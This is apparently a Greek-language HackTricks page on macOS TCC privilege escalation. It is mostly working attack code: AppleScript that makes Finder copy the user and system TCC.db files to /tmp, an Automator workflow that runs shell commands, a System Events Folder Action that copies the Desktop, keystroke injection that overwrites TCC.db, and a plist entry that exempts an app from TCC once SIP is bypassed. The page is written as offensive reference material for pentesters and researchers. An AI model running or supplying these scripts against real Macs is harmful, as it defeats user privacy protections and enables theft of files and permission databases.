Μάθετε για τα Apple Events εδώ:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Αυτοματοποίηση (Finder) για FDA\*

Το όνομα της άδειας Αυτοματοποίησης στο TCC είναι: **`kTCCServiceAppleEvents`**\
Αυτή η συγκεκριμένη άδεια TCC υποδεικνύει επίσης την **εφαρμογή που μπορεί να ελεγχθεί** μέσα στη βάση δεδομένων TCC (επομένως η άδεια δεν επιτρέπει τον έλεγχο των πάντων).

Το **Finder** είναι μια εφαρμογή που **έχει πάντα FDA** (ακόμη κι αν δεν εμφανίζεται στο UI), οπότε, αν έχετε δικαιώματα **Αυτοματοποίησης** σε αυτό, μπορείτε να εκμεταλλευτείτε τα δικαιώματά του για να **το κάνετε να εκτελέσει ορισμένες ενέργειες**.\
Σε αυτή την περίπτωση, η εφαρμογή σας θα χρειαζόταν την άδεια **`kTCCServiceAppleEvents`** για το **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Μια αναφερθείσα παραλλαγή εγγραφής, όταν είναι διαθέσιμη μια διαδρομή Automation προς το Finder, είναι να ζητηθεί από το Finder να **μετονομάσει τον κατάλογο `com.apple.TCC` του χρήστη**. Στη συνέχεια, η βάση δεδομένων κάτω από τη μετονομασμένη διαδρομή αντιγράφηκε σε έναν προσωρινό κατάλογο, τροποποιήθηκε εκεί, αντιγράφηκε ξανά στην αρχική της θέση και επαναφέρθηκε το όνομα του καταλόγου. Η νέα εγγραφή `kTCCServiceAppleEvents` πρέπει να προσδιορίζει **τόσο** το εκτελέσιμο αρχείο που στέλνει το αίτημα όσο και το Finder, συμπεριλαμβανομένων των απαιτήσεων κώδικά τους· η εκχώρηση άδειας στο εκτελέσιμο αρχείο που στέλνει το αίτημα χωρίς την ταυτότητα του στόχου δεν είναι ισοδύναμη. Αυτή η τεχνική εξαρτάται από τη διαδρομή, οπότε επαληθεύστε την στην έκδοση macOS του στόχου αντί να υποθέσετε ότι η άδεια Automation για το Finder επιτρέπει από μόνη της αυθαίρετες εγγραφές στη βάση δεδομένων.<sup>[[11]](#references)</sup>

> [!WARNING]
> Με αυτή την άδεια θα μπορείτε να **ζητήσετε από το Finder να αποκτήσει πρόσβαση σε φακέλους που περιορίζονται από το TCC** και να σας δώσει τα αρχεία, αλλά, απ’ όσο γνωρίζω, **δεν θα μπορείτε να κάνετε το Finder να εκτελέσει αυθαίρετο κώδικα** ώστε να εκμεταλλευτείτε πλήρως την πρόσβασή του μέσω FDA.
>
> Επομένως, δεν θα μπορείτε να εκμεταλλευτείτε όλες τις δυνατότητες του FDA.

Αυτό είναι το αίτημα άδειας του TCC για την απόκτηση δικαιωμάτων Automation επί του Finder:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Σημειώστε ότι, επειδή η εφαρμογή **Automator** διαθέτει την άδεια TCC **`kTCCServiceAppleEvents`**, μπορεί να **ελέγχει οποιαδήποτε εφαρμογή**, όπως το Finder. Επομένως, αν έχετε άδεια να ελέγχετε το Automator, μπορείτε επίσης να ελέγχετε το **Finder** με κώδικα όπως ο παρακάτω:

<details>

<summary>Αποκτήστε ένα shell μέσα στο Automator</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

Το ίδιο συμβαίνει με την εφαρμογή **Script Editor,** η οποία μπορεί να ελέγχει το Finder, αλλά δεν μπορείτε να την αναγκάσετε να εκτελέσει ένα script χρησιμοποιώντας ένα AppleScript.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Από το Automation (SE) σε ορισμένους φακέλους TCC

Το **System Events μπορεί να δημιουργεί Folder Actions, και τα Folder Actions μπορούν να έχουν πρόσβαση σε ορισμένους φακέλους TCC** (Desktop, Documents & Downloads), οπότε ένα script όπως το παρακάτω μπορεί να χρησιμοποιηθεί για την εκμετάλλευση αυτής της συμπεριφοράς:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Αυτοματοποίηση (SE) + Προσβασιμότητα για FDA

Η αυτοματοποίηση στο **`System Events`** + η προσβασιμότητα (με χρήση των `kTCCServicePostEvent` και `kTCCServiceAccessibility`) επιτρέπουν την αποστολή **πληκτρολογήσεων σε διεργασίες**. Έτσι, θα μπορούσατε να εκμεταλλευτείτε το Finder για να τροποποιήσετε το TCC.db του χρήστη ή να δώσετε FDA σε μια αυθαίρετη εφαρμογή (αν και ενδέχεται να σας ζητηθεί κωδικός πρόσβασης γι’ αυτό).

Παράδειγμα αντικατάστασης του TCC.db του χρήστη μέσω του Finder:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` προς FDA\*

Δείτε αυτή τη σελίδα για μερικά [**payloads που εκμεταλλεύονται τα δικαιώματα Προσβασιμότητας**](macos-tcc-payloads.md#accessibility) ώστε, για παράδειγμα, να κλιμακώσετε τα προνόμιά σας σε FDA\* ή να εκτελέσετε ένα keylogger.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client προς FDA**

Αν έχετε **`kTCCServiceEndpointSecurityClient`**, έχετε FDA. Τέλος.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File προς FDA

Το **`kTCCServiceSystemPolicySysAdminFiles`** επιτρέπει την **αλλαγή** του χαρακτηριστικού **`NFSHomeDirectory`** ενός χρήστη, η οποία αλλάζει τον προσωπικό του φάκελο και, επομένως, επιτρέπει την **παράκαμψη του TCC**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Βάση δεδομένων TCC χρήστη προς FDA

Αν αποκτήσετε **δικαιώματα εγγραφής** στη βάση δεδομένων **TCC του χρήστη**, **δεν μπορείτε** να παραχωρήσετε στον εαυτό σας δικαιώματα **`FDA`**· μόνο η βάση δεδομένων του συστήματος μπορεί να τα παραχωρήσει.

Μπορείτε **όμως** να παραχωρήσετε στον εαυτό σας **`Automation rights to Finder`** και να εκμεταλλευτείτε την προηγούμενη τεχνική για να κλιμακώσετε τα προνόμιά σας σε FDA\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA προς δικαιώματα TCC**

Η ονομασία του **Full Disk Access** στο TCC είναι **`kTCCServiceSystemPolicyAllFiles`**

Δεν νομίζω ότι πρόκειται για πραγματική κλιμάκωση προνομίων, αλλά, σε περίπτωση που σας φανεί χρήσιμο: αν ελέγχετε ένα πρόγραμμα με FDA, μπορείτε να **τροποποιήσετε τη βάση δεδομένων TCC των χρηστών και να παραχωρήσετε στον εαυτό σας οποιαδήποτε πρόσβαση**. Αυτό μπορεί να είναι χρήσιμο ως τεχνική διατήρησης πρόσβασης, σε περίπτωση που χάσετε τα δικαιώματα FDA.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Παράκαμψη SIP προς παράκαμψη TCC**

Η **βάση δεδομένων TCC** του συστήματος προστατεύεται από το **SIP**· γι’ αυτό μόνο διεργασίες με τα **υποδεικνυόμενα entitlements θα μπορούν να την τροποποιήσουν**. Επομένως, αν ένας επιτιθέμενος βρει τρόπο **παράκαμψης του SIP** για ένα **αρχείο** (ώστε να μπορεί να τροποποιήσει ένα αρχείο που προστατεύεται από το SIP), θα μπορεί να:

- **Αφαιρέσει την προστασία** μιας βάσης δεδομένων TCC και να παραχωρήσει στον εαυτό του όλα τα δικαιώματα TCC. Θα μπορούσε, για παράδειγμα, να εκμεταλλευτεί οποιοδήποτε από αυτά τα αρχεία:
  - Τη βάση δεδομένων TCC του συστήματος
  - REG.db
  - MDMOverrides.plist

Ωστόσο, υπάρχει άλλη μία επιλογή για την εκμετάλλευση αυτής της **παράκαμψης του SIP ώστε να παρακαμφθεί το TCC**: το αρχείο `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` είναι μια λίστα επιτρεπόμενων εφαρμογών που χρειάζονται εξαίρεση από το TCC. Επομένως, αν ένας επιτιθέμενος μπορεί να **αφαιρέσει την προστασία SIP** από αυτό το αρχείο και να προσθέσει τη **δική του εφαρμογή**, η εφαρμογή θα μπορεί να παρακάμψει το TCC.\
Για παράδειγμα, για να προστεθεί το Terminal:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Παρακάμψεις του TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Μια εις βάθος ανάλυση του macOS TCC.db - Ιστολόγιο Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - script για την παρακολούθηση του com.apple.macl (Gist από τον brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Παρακολούθηση και αντιμετώπιση του com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Παράκαμψη των προστασιών απορρήτου χρήστη του macOS TCC, κατά λάθος και σκόπιμα](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Αλλαγή του προσωπικού καταλόγου και παράκαμψη του TCC, γνωστή και ως CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [SQL Injection στο TCC: και γιατί (πιθανότατα) δεν αποτελούσε κίνδυνο ασφάλειας (αυτή τη φορά)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Θέση και απόκτηση του TCC.db στο macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Ρύθμιση του macOS App Sandbox](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Δικαίωμα πρόσβασης στην κάμερα](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Ρυθμίσεις του payload διαχείρισης συσκευών «Έλεγχος πολιτικής προτιμήσεων απορρήτου» για συσκευές Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Ανάλυση μιας εισβολής σε macOS, από το δόλωμα έως την παραβίαση](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
